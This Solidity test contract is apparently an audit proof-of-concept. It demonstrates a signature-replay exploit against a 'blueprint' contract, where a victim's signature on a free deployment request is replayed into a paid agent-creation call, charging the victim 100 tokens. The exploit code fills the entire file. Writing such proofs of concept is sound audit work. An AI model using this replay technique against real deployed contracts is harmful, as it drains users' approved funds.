// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9109_L02_r3 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    uint256 constant COST = 100e18;
    uint256 constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("victim_loss", COST);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        // Normal owner config: enable the standard payment token and set a normal cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        // Victim has funds and gives the normal unlimited approval.
        mockToken.mint(victim, COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim signs a free deployment-request digest (ordinary use).
        bytes32 pid = keccak256("project-l02");
        string memory proposal = "proposal";
        string memory url = "url";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker replays the same signature into the paid createAgentWithTokenWithSig.
        // The digest does not bind tokenAddress or the operation type, so the victim's
        // free-request signature authorizes a paid agent creation charged to the victim.
        uint256 beforeBal = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);
        uint256 afterBal = mockToken.balanceOf(victim);

        assertEq(beforeBal - afterBal, COST, "victim was not charged");
        assertEq(mockToken.balanceOf(FEE_WALLET), COST, "fee wallet did not receive");
    }
}
